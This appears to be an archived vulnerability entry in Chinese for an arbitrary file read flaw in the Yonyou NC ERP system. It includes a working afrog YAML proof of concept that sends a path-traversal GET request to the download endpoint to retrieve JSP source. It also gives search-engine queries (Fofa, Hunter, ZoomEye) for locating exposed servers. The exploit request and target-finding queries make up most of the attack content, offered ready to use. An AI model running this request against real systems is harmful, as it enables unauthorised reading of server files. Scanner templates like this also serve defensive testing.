---
title: 'yonyou-nc-download-fileread: 用友NC download文件存在任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友NC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-download-fileread.yaml
biupoc_url: https://poc.biu.life/ti/TDSZ1cyQfmXDVHzPwyzTP9oXc-hEndueivbP4-SGj6YOcdHibjPMEzTnp303hLJs0USbcQ4o8g3nkVAMziZzLh41TEw10dt6AaBRaEQDuhC-hfXHBkQ-6Nzf57VpWtYlJhLU
references:
- https://github.com/zan8in/pocwiki/blob/main/%E7%94%A8%E5%8F%8BNC%E7%9A%84download%E6%96%87%E4%BB%B6%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2232588.html
- https://www.cnblogs.com/pursue-security/p/17764545.html
- https://github.com/fliggyaa/fscanpoc
- https://www.lmboke.com/archives/yong-you-nc-downcoursewareren-yi-wen-jian-du-qu
- https://cn-sec.com/archives/2191124.html
- https://mrxn.net/jswz/yonyou-ncc-LfwFileUploadServlet-rce.html
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E7%B3%BB%E7%BB%9FprintBill%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# yonyou-nc-download-fileread: 用友NC download文件存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TDSZ1cyQfmXDVHzPwyzTP9oXc-hEndueivbP4-SGj6YOcdHibjPMEzTnp303hLJs0USbcQ4o8g3nkVAMziZzLh41TEw10dt6AaBRaEQDuhC-hfXHBkQ-6Nzf57VpWtYlJhLU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友NC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友NC的download文件存在任意文件读取漏洞，攻击者可以利用该漏洞读取服务器上的敏感文件。Fofa: app="用友-UFIDA-NC"Hunter: web.title="YONYOU NC"ZoomEye: app:"Yonyou NC httpd"

## PoC

```yaml
id: yonyou-nc-download-fileread

info:
  name: 用友NC download文件存在任意文件读取漏洞
  author: Y3y1ng
  severity: high
  verified: true
  description: |-
    用友NC的download文件存在任意文件读取漏洞，攻击者可以利用该漏洞读取服务器上的敏感文件。
    Fofa: app="用友-UFIDA-NC"
    Hunter: web.title="YONYOU NC"
    ZoomEye: app:"Yonyou NC httpd"
  reference:
    - https://mp.weixin.qq.com/s/oVRiOXEG9cxEtyE8q0UKZQ
  tags: yonyou,fileread
  created: 2023/12/04
rules:
  r0:
    request:
      method: GET
      path: /portal/pt/xml/file/download?pageId=login&filename=..%5Cindex.jsp
    expression: |
      response.status == 200 &&
      response.body.bcontains(b"response.addHeader") &&
      response.body.bcontains(b"request.getSession")
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-nc-download-fileread-用友nc-download文件存在任意文件读取漏洞.yaml`](../../pocs/2025/2025_yonyou-nc-download-fileread-用友nc-download文件存在任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-download-fileread.yaml
- https://github.com/zan8in/pocwiki/blob/main/%E7%94%A8%E5%8F%8BNC%E7%9A%84download%E6%96%87%E4%BB%B6%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2232588.html
- https://www.cnblogs.com/pursue-security/p/17764545.html
- https://github.com/fliggyaa/fscanpoc
- https://www.lmboke.com/archives/yong-you-nc-downcoursewareren-yi-wen-jian-du-qu
- https://cn-sec.com/archives/2191124.html
- https://mrxn.net/jswz/yonyou-ncc-LfwFileUploadServlet-rce.html
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E7%B3%BB%E7%BB%9FprintBill%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
